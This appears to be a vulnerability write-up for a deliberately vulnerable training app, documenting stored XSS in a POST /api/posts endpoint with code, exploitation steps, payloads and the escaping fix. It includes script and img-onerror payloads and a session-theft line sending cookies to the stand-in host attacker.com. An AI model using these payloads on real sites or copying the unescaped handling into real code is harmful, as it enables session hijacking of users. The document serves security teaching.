# Cross-Site Scripting (XSS)

## Summary
When `SECURE_MODE=false`, the post creation endpoint stores title and content without sanitization and returns raw HTML to the client. If the frontend renders this content as HTML instead of escaping it, an attacker can inject JavaScript via post content. Stored XSS persists and executes for every user who views the post.

## Endpoint
`POST /api/posts`

## Vulnerable Code
**postController.js:**

```javascript
// POST /api/posts
// Create a post with the logged-in user as author.
// VULNERABILITY (SECURE_MODE=false): XSS - allows raw HTML, stores without sanitization,
// returns raw content. When frontend renders without escaping, script injection occurs.
exports.createPost = async (req, res, next) => {
  try {
    // ...
    const post = await Post.create({
      title: SECURE_MODE ? escapeHtml(title) : title,
      content: SECURE_MODE ? escapeHtml(content) : content,
      author: req.user.id,
    });

    return res.status(201).json({
      post: sanitizePost(post, SECURE_MODE),
    });
```

**postController.js (sanitizePost - SECURE_MODE=false omits escaping):**

```javascript
const sanitizePost = (postDoc, escapeForXss = false) => {
  if (!postDoc) return null;
  const { _id, title, content, author, createdAt, updatedAt } = postDoc;
  return {
    id: _id.toString(),
    title: escapeForXss ? escapeHtml(title) : title,
    content: escapeForXss ? escapeHtml(content) : content,
    author,
    createdAt,
    updatedAt,
  };
};
```

When `SECURE_MODE=false`, `sanitizePost(post, SECURE_MODE)` passes `false` for `escapeForXss`, so raw content is stored and returned.

## Exploitation Steps
1. Ensure `SECURE_MODE=false` in the backend environment.
2. Register and log in as a user to obtain a valid JWT.
3. Create a post with malicious content in the title or body.
4. Send `POST /api/posts` with `Content-Type: application/json` and a payload containing HTML/script.
5. The server stores the content unsanitized and returns it in the response.
6. When a victim views the post in a frontend that renders the content as HTML (e.g., `innerHTML` or `dangerouslySetInnerHTML`), the script executes in the victim's browser.

## Payload
```json
{
  "title": "Normal Title",
  "content": "<script>alert(document.cookie)</script><p>Legitimate post body.</p>"
}
```

**Alternative (img onerror):**
```json
{
  "title": "<img src=x onerror=alert(1)>",
  "content": "Post content."
}
```

**Session theft example:**
```json
{
  "title": "Interesting Article",
  "content": "<script>fetch('https://attacker.com/steal?c='+document.cookie)</script>"
}
```

## Result
- The malicious content is stored in the database and returned in API responses.
- When rendered as HTML by the frontend, the injected script runs in the victim's browser context.
- Stored XSS affects every user who views the post.
- Attackers can steal session tokens, perform actions as the victim, or deface content.


## Impact
- Session hijacking via cookie theft (e.g., JWT in localStorage or cookies).
- Unauthorized actions performed in the victim's session.
- Phishing or credential harvesting via fake forms.
- Defacement or malware distribution via injected content.
- Stored XSS provides a wide blast radius because it persists and affects all viewers.

## Root Cause
User-supplied content is neither sanitized on input nor escaped on output when `SECURE_MODE=false`. The `escapeHtml` function exists but is only used when `SECURE_MODE=true`. The API returns raw content, and a frontend that renders it as HTML enables script execution.

## Secure Mode Fix
When `SECURE_MODE=true`, both storage and output are sanitized:

```javascript
const post = await Post.create({
  title: SECURE_MODE ? escapeHtml(title) : title,
  content: SECURE_MODE ? escapeHtml(content) : content,
  author: req.user.id,
});

return res.status(201).json({
  post: sanitizePost(post, SECURE_MODE),
});
```

`sanitizePost` escapes title and content when `escapeForXss` is true:

```javascript
const escapeHtml = (str) => {
  if (str == null || typeof str !== 'string') return str;
  return str
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#039;');
};

const sanitizePost = (postDoc, escapeForXss = false) => {
  // ...
  return {
    title: escapeForXss ? escapeHtml(title) : title,
    content: escapeForXss ? escapeHtml(content) : content,
    // ...
  };
};
```

HTML special characters are neutralized so script tags and event handlers cannot execute.

## CWE Mapping
- **CWE-79**: Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting')
- **CWE-80**: Improper Neutralization of Script-Related HTML Tags in a Web Page
